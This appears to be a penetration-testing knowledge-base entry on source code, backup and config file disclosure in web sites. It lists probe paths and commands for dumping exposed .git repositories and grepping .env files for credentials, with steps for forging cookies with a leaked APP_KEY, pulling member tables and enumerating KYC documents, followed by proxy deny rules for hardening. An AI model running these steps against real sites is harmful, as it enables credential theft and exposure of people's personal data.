---
title: Source Code / Backup / Config Disclosure
cve: None (deployment flaw)
severity: high
cvss: 7.5
product: Generic Web (PHP/Java/Node custom-built sites)
versions: Any
ports: 80, 443, 8080
keywords: .git, .svn, env, backup, zip, sourcemap, swagger, source code disclosure
verified: false
sources: Compiled from public material (business logic / implementation / config flaw class, no CVE; references at end of document)
---

## Fingerprinting

Scan these path categories in priority order (highest hit rate for this class of site):

```
Backups:  /www.zip /web.zip /wwwroot.zip /backup.zip /bak.zip /1.zip /<domain>.zip
          /<domain>.tar.gz /db.sql /dump.sql /sql.zip /temp/ /backup/ /bak/
VCS:      /.git/HEAD  /.git/config  /.svn/wc.db  /.hg/
Config:   /.env  /.env.bak  /config.php.bak  /config/config.php~  /.index.php.swp
          /application/database.php  /config/database.php  /web.config
Docs:     /swagger-ui.html  /v2/api-docs  /doc.html  /composer.json  /package.json
Frontend: /static/js/app.js.map  /assets/index-*.js.map  /config.js  /env.js
```

Don't rely on a 200 alone: check `Content-Length`, `Content-Type`, and the first bytes (`PK\x03\x04`=zip, `SQL dump`, `{`=JSON) together; `/.git/HEAD` only counts as a true hit if it returns `ref: refs/heads/master`.

## Prerequisites

- The reverse proxy/CDN does not uniformly block sensitive extensions (many only block `/admin`).
- **Connect directly to the origin**: CDNs often cache `.git` as 404; the origin is the ground truth (see `kb-triage/fingerprint-workflow.md` and the CDN section for origin discovery).

## PoC

```bash
# Version control repos
git-dumper http://target/.git/ ./src          # or GitHack
sqlite3 .svn/wc.db "select local_relpath from NODES limit 50"

# Config
curl -s http://target/.env | grep -Ei 'DB_|REDIS|OSS|SMS|PAY|SECRET|APP_KEY'

# Backups (confirm it's a zip before downloading)
curl -sI http://target/www.zip | grep -Ei 'content-type|content-length'

# Frontend sourcemap reconstruction
npx source-map-explorer app.js.map
```

## Exploitation Steps

1. Bulk-scan paths → on a hit, immediately grab "directly usable secrets": DB credentials, Redis password, OSS AK/SK, SMS service key, payment merchant ID and private key, JWT secret.
2. After dumping `.git`, audit routes and auth middleware, focusing on endpoints that "check permissions only on the frontend" (pair with `api-idor-bola.md`).
3. Laravel `.env` `APP_KEY` disclosure → framework-encrypted strings and cookies can be decrypted/forged.
4. Get the DB → member/order/agent/withdrawal-review tables; get the OSS AK → enumerate KYC ID documents and statements in the bucket.
5. These are static files with no artifacts left on the host; but downloads leave traces in the access log (e.g., `GET /.git/HEAD`), so mark your own request timestamps during forensics.

## Remediation & Mitigation (Hardening)

- Uniform deny rules on the reverse proxy: `\.(git|svn|hg)(/|$)`, `\.(zip|tar\.gz|sql|bak|swp|old|save)$`, `\.env`, `\.map$`.
- Keep backup files outside the webroot; CI/CD must not deploy `.env`, `.git`, or sourcemaps to production.
- Periodically scan for "deployment residue" (the path table above is itself a checklist).

## References

- OWASP WSTG-INFO-05 (Enumerate Applications on Webserver); GitHack / git-dumper project documentation.
